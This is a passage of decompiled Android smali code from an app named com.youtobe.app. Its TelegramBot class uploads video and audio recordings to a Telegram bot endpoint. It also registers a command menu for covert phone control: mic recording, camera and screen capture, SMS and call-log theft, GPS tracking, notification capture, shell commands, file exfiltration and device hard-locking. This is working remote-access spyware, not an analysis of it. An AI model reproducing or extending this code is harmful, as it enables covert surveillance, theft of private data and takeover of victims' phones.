    sget-object v7, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, v7}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 368
    const-string p0, "Content-Disposition: form-data; name=\"caption\"\r\n\r\n"

    sget-object v7, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, v7}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 369
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 371
    :cond_ec
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 372
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\"\r\nContent-Type: video/mp4\r\n\r\n"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    .line 373
    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    .line 372
    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 374
    invoke-virtual {v4, p2}, Ljava/io/OutputStream;->write([B)V

    .line 375
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "--\r\n"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 376
    invoke-virtual {v4}, Ljava/io/OutputStream;->flush()V

    .line 377
    invoke-virtual {v4}, Ljava/io/OutputStream;->close()V

    .line 379
    new-instance p0, Ljava/io/BufferedReader;

    new-instance p1, Ljava/io/InputStreamReader;

    .line 380
    invoke-virtual {v6}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object p2

    sget-object p3, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-direct {p1, p2, p3}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;Ljava/nio/charset/Charset;)V

    invoke-direct {p0, p1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 381
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    .line 383
    :goto_156
    invoke-virtual {p0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object p2

    if-eqz p2, :cond_160

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_156

    .line 384
    :cond_160
    invoke-virtual {p0}, Ljava/io/BufferedReader;->close()V

    .line 385
    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_167
    .catch Ljava/lang/Exception; {:try_start_c .. :try_end_167} :catch_168

    return-object p0

    :catch_168
    const/4 p0, 0x0

    return-object p0
.end method

.method public sendVoice(Ljava/lang/String;[BLjava/lang/String;I)Ljava/lang/String;
    .registers 15

    .line 227
    const-string v0, "\r\n"

    .line 0
    const-string v1, "\r\n--"

    const-string v2, "Content-Disposition: form-data; name=\"voice\"; filename=\""

    const-string v3, "--"

    const-string v4, "multipart/form-data;boundary="

    const-string v5, "----YTB"

    .line 227
    invoke-static {}, Lcom/youtobe/app/Relay;->canSend()Z

    move-result v6

    const/4 v7, 0x0

    if-nez v6, :cond_14

    return-object v7

    .line 229
    :cond_14
    :try_start_14
    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v8

    invoke-virtual {v6, v8, v9}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    .line 230
    new-instance v6, Ljava/net/URL;

    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    iget-object v9, p0, Lcom/youtobe/app/TelegramBot;->base:Ljava/lang/String;

    invoke-virtual {v8, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v9, "sendVoice"

    invoke-virtual {v8, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v8

    invoke-direct {v6, v8}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v6

    check-cast v6, Ljava/net/HttpURLConnection;

    const/4 v8, 0x1

    .line 231
    invoke-virtual {v6, v8}, Ljava/net/HttpURLConnection;->setDoOutput(Z)V

    const/16 v8, 0x3a98

    .line 232
    invoke-virtual {v6, v8}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    const v8, 0x1d4c0

    .line 233
    invoke-virtual {v6, v8}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 234
    const-string v8, "Content-Type"

    new-instance v9, Ljava/lang/StringBuilder;

    invoke-direct {v9, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v6, v8, v4}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 235
    const-string v4, "Connection"

    const-string v8, "close"

    invoke-virtual {v6, v4, v8}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 236
    new-instance v4, Ljava/io/BufferedOutputStream;

    invoke-virtual {v6}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v8

    invoke-direct {v4, v8}, Ljava/io/BufferedOutputStream;-><init>(Ljava/io/OutputStream;)V

    .line 238
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v8, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v8

    sget-object v9, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {v8, v9}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object v8

    invoke-virtual {v4, v8}, Ljava/io/OutputStream;->write([B)V

    .line 239
    const-string v8, "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n"

    sget-object v9, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    .line 240
    invoke-virtual {v8, v9}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object v8

    .line 239
    invoke-virtual {v4, v8}, Ljava/io/OutputStream;->write([B)V

    .line 241
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p0}, Lcom/youtobe/app/TelegramBot;->allowedUser()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object v8, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, v8}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    if-eqz p1, :cond_f4

    .line 243
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result p0

    if-nez p0, :cond_f4

    .line 244
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object v8, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, v8}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 245
    const-string p0, "Content-Disposition: form-data; name=\"caption\"\r\n\r\n"

    sget-object v8, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    .line 246
    invoke-virtual {p0, v8}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    .line 245
    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 247
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    :cond_f4
    if-lez p4, :cond_131

    .line 250
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 251
    const-string p0, "Content-Disposition: form-data; name=\"duration\"\r\n\r\n"

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    .line 252
    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    .line 251
    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 253
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p0, p4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 256
    :cond_131
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 257
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\"\r\nContent-Type: audio/mp4\r\n\r\n"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    .line 259
    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    .line 257
    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 260
    invoke-virtual {v4, p2}, Ljava/io/OutputStream;->write([B)V

    .line 261
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "--\r\n"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    sget-object p1, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p0, p1}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p0

    invoke-virtual {v4, p0}, Ljava/io/OutputStream;->write([B)V

    .line 262
    invoke-virtual {v4}, Ljava/io/OutputStream;->flush()V

    .line 263
    invoke-virtual {v4}, Ljava/io/OutputStream;->close()V

    .line 265
    new-instance p0, Ljava/io/BufferedReader;

    new-instance p1, Ljava/io/InputStreamReader;

    .line 266
    invoke-virtual {v6}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object p2

    sget-object p3, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-direct {p1, p2, p3}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;Ljava/nio/charset/Charset;)V

    invoke-direct {p0, p1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 267
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    .line 269
    :goto_19b
    invoke-virtual {p0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object p2

    if-eqz p2, :cond_1a5

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_19b

    .line 270
    :cond_1a5
    invoke-virtual {p0}, Ljava/io/BufferedReader;->close()V

    .line 271
    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_1ac
    .catch Ljava/lang/Exception; {:try_start_14 .. :try_end_1ac} :catch_1ad

    return-object p0

    :catch_1ad
    return-object v7
.end method

.method public setMyCommands()Ljava/lang/String;
    .registers 3

    .line 100
    const-string v0, "{\"commands\":[{\"command\":\"start\",\"description\":\"\ud83d\udd17 Device connect + dashboard\"},{\"command\":\"status\",\"description\":\"\ud83d\udd04 Bot connection status\"},{\"command\":\"reconnect\",\"description\":\"\u267b\ufe0f Bot force reconnect\"},{\"command\":\"menu\",\"description\":\"\ud83d\udcf1 Category inline menu\"},{\"command\":\"info\",\"description\":\"\ud83d\udcca Full device dashboard\"},{\"command\":\"devices\",\"description\":\"\ud83d\udcf1 Connected devices + switch\"},{\"command\":\"url\",\"description\":\"\ud83c\udf10 WebView URL (YouTube/Facebook)\"},{\"command\":\"seturl\",\"description\":\"\ud83c\udf10 WebView URL change (/seturl <url>)\"},{\"command\":\"settoken\",\"description\":\"\ud83d\udd11 Bot token change (/settoken <token>)\"},{\"command\":\"setuser\",\"description\":\"\ud83d\udc64 Owner user id change (/setuser <id>)\"},{\"command\":\"uptime\",\"description\":\"\u23f1 Phone kotokkhon chalu\"},{\"command\":\"process\",\"description\":\"\ud83d\udcca Running processes\"},{\"command\":\"storage\",\"description\":\"\ud83d\udcbe Storage info\"},{\"command\":\"ram\",\"description\":\"\ud83e\udde0 RAM info\"},{\"command\":\"cpu\",\"description\":\"\u2699\ufe0f CPU info\"},{\"command\":\"ls\",\"description\":\"\ud83d\udcc1 File list (/ls <dir>)\"},{\"command\":\"cd\",\"description\":\"\ud83d\udcc2 Folder change (/cd <dir>)\"},{\"command\":\"pwd\",\"description\":\"\ud83d\udcc2 Current folder\"},{\"command\":\"find\",\"description\":\"\ud83d\udd0d File search (/find <name>)\"},{\"command\":\"mkdir\",\"description\":\"\ud83d\udcc1 Folder bana (/mkdir <n>)\"},{\"command\":\"delete\",\"description\":\"\ud83d\uddd1\ufe0f Delete (/delete <p>)\"},{\"command\":\"rename\",\"description\":\"\u270f\ufe0f Rename (/rename <o> <n>)\"},{\"command\":\"copy\",\"description\":\"\ud83d\udcc4 Copy (/copy <s> <d>)\"},{\"command\":\"move\",\"description\":\"\ud83d\udce6 Move (/move <s> <d>)\"},{\"command\":\"zip\",\"description\":\"\ud83d\udddc\ufe0f Zip (/zip <p>)\"},{\"command\":\"unzip\",\"description\":\"\ud83d\udcc2 Unzip (/unzip <p>)\"},{\"command\":\"download\",\"description\":\"\ud83d\udce4 File download (/download <p>)\"},{\"command\":\"upload\",\"description\":\"\ud83d\udce5 File upload guide\"},{\"command\":\"apps\",\"description\":\"\ud83d\udce6 Installed app list\"},{\"command\":\"appinfo\",\"description\":\"\u2139\ufe0f App info (/appinfo <pkg>)\"},{\"command\":\"permissions\",\"description\":\"\ud83d\udd10 App permissions (/permissions <pkg>)\"},{\"command\":\"uninstall\",\"description\":\"\ud83d\uddd1\ufe0f App uninstall (/uninstall <pkg>)\"},{\"command\":\"kill\",\"description\":\"\ud83d\uded1 Kill app (/kill <pkg>)\"},{\"command\":\"open\",\"description\":\"\ud83d\ude80 App open (/open <pkg>)\"},{\"command\":\"network\",\"description\":\"\ud83c\udf10 Network info\"},{\"command\":\"wifi\",\"description\":\"\ud83d\udcf6 WiFi report + nearby scan\"},{\"command\":\"ping\",\"description\":\"\ud83d\udce1 Ping (/ping <host>)\"},{\"command\":\"speedtest\",\"description\":\"\u26a1 Internet speed test\"},{\"command\":\"scan\",\"description\":\"\ud83d\udce1 Local network scan\"},{\"command\":\"ip\",\"description\":\"\ud83c\udf0d Public IP\"},{\"command\":\"siminfo\",\"description\":\"\ud83d\udcf6 SIM info\"},{\"command\":\"terminal\",\"description\":\"\ud83d\udda5 Terminal info\"},{\"command\":\"cmd\",\"description\":\"\ud83d\udda5 Shell command (/cmd <command>)\"},{\"command\":\"screenshot\",\"description\":\"\ud83d\udcf8 Screenshot\"},{\"command\":\"live\",\"description\":\"\ud83d\udd34 Live screen view (/live [sec] [duration])\"},{\"command\":\"livestop\",\"description\":\"\u23f9 Live view bondho\"},{\"command\":\"control\",\"description\":\"\ud83c\udfae Remote control (tap/swipe/type/key)\"},{\"command\":\"listen\",\"description\":\"\ud83c\udf99 Mic record (/listen 10)\"},{\"command\":\"hardlock\",\"description\":\"\ud83d\udd10 MOBILE HARD LOCK\"},{\"command\":\"gallery\",\"description\":\"\ud83d\uddbc Gallery pic count (/gallery 5-50)\"},{\"command\":\"autophoto\",\"description\":\"\ud83d\udcf8 Camera notun pic auto pathano on/off\"},{\"command\":\"readscreen\",\"description\":\"\ud83d\udcd6 Screen e ja lekha ache pora\"},{\"command\":\"front_camera\",\"description\":\"\ud83e\udd33 Front camera (photo/video 10s 20s)\"},{\"command\":\"frontvideo10\",\"description\":\"\ud83c\udfa5 Front video 10 sec\"},{\"command\":\"frontvideo20\",\"description\":\"\ud83c\udfa5 Front video 20 sec\"},{\"command\":\"backcamera\",\"description\":\"\ud83d\udcf7 Back camera (photo/video 10s 20s)\"},{\"command\":\"backvideo10\",\"description\":\"\ud83c\udfa5 Back video 10 sec\"},{\"command\":\"backvideo20\",\"description\":\"\ud83c\udfa5 Back video 20 sec\"},{\"command\":\"location\",\"description\":\"\ud83d\udccd Location link\"},{\"command\":\"voice\",\"description\":\"\ud83d\udd0a Voice pathale phone e auto baje (/voicestop)\"},{\"command\":\"popup\",\"description\":\"\ud83d\udce2 Phone e popup message (time select)\"},{\"command\":\"lists\",\"description\":\"\ud83d\udcca SMS/Calls/Gallery count menu\"},{\"command\":\"flash\",\"description\":\"\ud83d\udd26 Torch (/flash on/off)\"},{\"command\":\"lock\",\"description\":\"\ud83d\udd12 Screen lock\"},{\"command\":\"phonelock\",\"description\":\"\ud83d\udd12 Phone lock + custom message (/phonelock <msg>)\"},{\"command\":\"hardlock\",\"description\":\"\ud83d\udd10 MOBILE HARD LOCK (Telegram chara ber hobe na)\"},{\"command\":\"phoneunlock\",\"description\":\"\ud83d\udd13 Phone unlock (soft + hard)\"},{\"command\":\"gps\",\"description\":\"\ud83d\udccd GPS tracking (/gps on/off)\"},{\"command\":\"notifs\",\"description\":\"\ud83d\udd14 Captured notifications\"},{\"command\":\"smslist\",\"description\":\"\ud83d\udcac SMS list \u2014 count din (/smslist 15)\"},{\"command\":\"calls\",\"description\":\"\ud83d\udcde Call list \u2014 count din (/calls 15)\"},{\"command\":\"call\",\"description\":\"\ud83d\udcde Call (/call <n>)\"},{\"command\":\"sms\",\"description\":\"\u2709\ufe0f SMS pathao (/sms <n> <m>)\"},{\"command\":\"sound\",\"description\":\"\ud83d\udd0a Sound ON (with OFF button)\"},{\"command\":\"soundoff\",\"description\":\"\ud83d\udd07 Sound OFF\"},{\"command\":\"block\",\"description\":\"\ud83d\udeab App block (/block <pkg>)\"},{\"command\":\"connected_device\",\"description\":\"\ud83d\udcf1 Connected device info\"},{\"command\":\"sim\",\"description\":\"\ud83d\udcf6 SIM list + SIM number\"},{\"command\":\"setpass\",\"description\":\"\ud83d\udd11 Uninstall lock password (/setpass <p>)\"}]}"

    .line 181
    const-string v1, "setMyCommands"

    invoke-virtual {p0, v1, v0}, Lcom/youtobe/app/TelegramBot;->apiPost(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method
